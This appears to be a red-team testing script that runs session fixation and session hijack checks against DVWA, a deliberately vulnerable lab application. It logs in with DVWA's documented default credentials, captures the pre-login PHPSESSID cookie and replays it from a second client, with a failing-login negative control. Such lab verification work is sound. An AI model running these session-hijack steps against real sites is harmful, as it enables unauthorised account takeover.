"""DVWA session adapter for session.py's `login`/`login`(`LoginWithToken`)/`auth_headers`
parameters (2026-12-24, unseen-target follow-up to
docs/evidence/red/2026-12-24_unseen-target-dvwa.md).

Not part of services/red/red/domains/web/, for the same reason
unseen_target_dvwa_login.py is kept out of it: a one-off demo-target adapter, not a wired-in
lab target. `session.py` itself only gained a new `auth_headers` parameter for this
follow-up -- `cookie_name`, `cookie_path`, `protected_path` and `login` were already
parameters before this file existed; `SessionFixationOracle`/`SessionHijackOracle` and
`has_access` are untouched.

DVWA has no self-registration (unlike Juice Shop's `register_and_login`): its only seeded
account is `admin`/`password`, so the adapters below ignore the `email`/account string
`session.py` passes them and always authenticate as that one account -- an honest limitation,
not a bug (every run against DVWA is "the same one account", not a fresh throwaway one).

Usage (inside the triad-red-api image, attached to the triad_lab_targets network):

    docker compose --profile red build red-api
    docker run --rm --network triad_lab_targets \
        --entrypoint python triad-red-api:latest scripts/unseen_target_dvwa_session.py
"""

import re
import sys
from pathlib import Path

if "/app" not in sys.path and Path("/app").is_dir():
    sys.path.insert(0, "/app")

from red.adapters.http import HttpTool  # noqa: E402
from red.domains.web import session  # noqa: E402
from red.scope import ScopeGuard  # noqa: E402

TOKEN_RE = re.compile(r"name=['\"]user_token['\"] value=['\"]([0-9a-f]+)['\"]")
DVWA_USERNAME = "admin"
DVWA_PASSWORD = "password"  # noqa: S105 - DVWA's own seeded, documented default, not a real secret


def _token(text: str) -> str | None:
    match = TOKEN_RE.search(text)
    return match.group(1) if match else None


def dvwa_fixation_login(http: HttpTool, base_url: str, _account: str) -> bool:
    """`session.Login` for `session.run(..., login=dvwa_fixation_login)`. `_account` (the
    `email` argument `run()` passes) is ignored -- see the module docstring's honest limit."""
    base = base_url.rstrip("/")
    get_result = http.request("GET", base + "/login.php")
    token = _token(get_result.text)
    result = http.request(
        "POST", base + "/login.php",
        data={"username": DVWA_USERNAME, "password": DVWA_PASSWORD, "user_token": token or "", "Login": "Login"},
    )
    return result.status == 302 and "index.php" in (result.headers.get("location") or "")


def dvwa_fixation_login_wrong_password(http: HttpTool, base_url: str, _account: str) -> bool:
    """Negative control: a login that deliberately fails, to prove `run()` correctly reports
    INCONCLUSIVE rather than a false VERIFIED when there was never a real login to fix."""
    base = base_url.rstrip("/")
    get_result = http.request("GET", base + "/login.php")
    token = _token(get_result.text)
    result = http.request(
        "POST", base + "/login.php",
        data={"username": DVWA_USERNAME, "password": "definitely-wrong", "user_token": token or "", "Login": "Login"},
    )
    return result.status == 302 and "index.php" in (result.headers.get("location") or "")


SET_COOKIE_RE = re.compile(r"PHPSESSID=([^;]+)")


def dvwa_login_token(http: HttpTool, base_url: str, _account: str) -> str | None:
    """`session.LoginWithToken` for `session.run_hijack(..., login=dvwa_login_token)`. DVWA's
    PHPSESSID is issued on the first GET, before login, and (per the fixation check above)
    never rotated at login -- so the value captured before login IS the victim's own live,
    logged-in session value afterwards."""
    base = base_url.rstrip("/")
    get_result = http.request("GET", base + "/")
    match = SET_COOKIE_RE.search(get_result.headers.get("set-cookie") or "")
    if match is None:
        return None
    phpsessid = match.group(1)
    login_get = http.request("GET", base + "/login.php")
    token = _token(login_get.text)
    login_result = http.request(
        "POST", base + "/login.php",
        data={"username": DVWA_USERNAME, "password": DVWA_PASSWORD, "user_token": token or "", "Login": "Login"},
    )
    if login_result.status != 302 or "index.php" not in (login_result.headers.get("location") or ""):
        return None
    return phpsessid


def dvwa_auth_headers(token: str) -> dict[str, str]:
    """`session.AuthHeaders`: DVWA's session is a plain cookie, no bearer header at all."""
    return {"Cookie": f"PHPSESSID={token}"}


if __name__ == "__main__":
    dvwa = sys.argv[1] if len(sys.argv) > 1 else "http://172.30.0.60"
    run_id = "EXR-20261224-DVWASES1"

    def new_http() -> HttpTool:
        return HttpTool(run_id, guard=ScopeGuard())

    print("Session fixation check against DVWA: does the PRE-login PHPSESSID cookie keep")
    print("working AFTER login (DVWA never calls session_regenerate_id() -- checked in the")
    print("container's own dvwa/includes/dvwaPage.inc.php)?")
    finding = session.run(
        new_http, base_url=dvwa, cookie_name="PHPSESSID", protected_path="/security.php",
        login=dvwa_fixation_login, email="admin",
    )
    print("  session.run() ->", finding)
    if finding is not None:
        print("  verdict:", finding.verdict, "| observed:", finding.proof.observed)

    print("\nNegative control: with a login that always fails (wrong password), the result")
    print("must be INCONCLUSIVE, not a false positive.")
    control = session.run(
        new_http, base_url=dvwa, cookie_name="PHPSESSID", protected_path="/security.php",
        login=dvwa_fixation_login_wrong_password, email="admin",
    )
    print("  session.run() (wrong password) ->", control)

    print("\nSession hijack check against DVWA: does a second, independent client that never")
    print("logs in gain the victim's own access merely by replaying the victim's captured")
    print("PHPSESSID cookie, sent as `Cookie: PHPSESSID=...` (no bearer header at all)?")
    hijack_finding = session.run_hijack(
        new_http, base_url=dvwa, protected_path="/security.php",
        login=dvwa_login_token, email="admin", auth_headers=dvwa_auth_headers,
    )
    print("  session.run_hijack() ->", hijack_finding)
    if hijack_finding is not None:
        print("  verdict:", hijack_finding.verdict, "| observed:", hijack_finding.proof.observed)
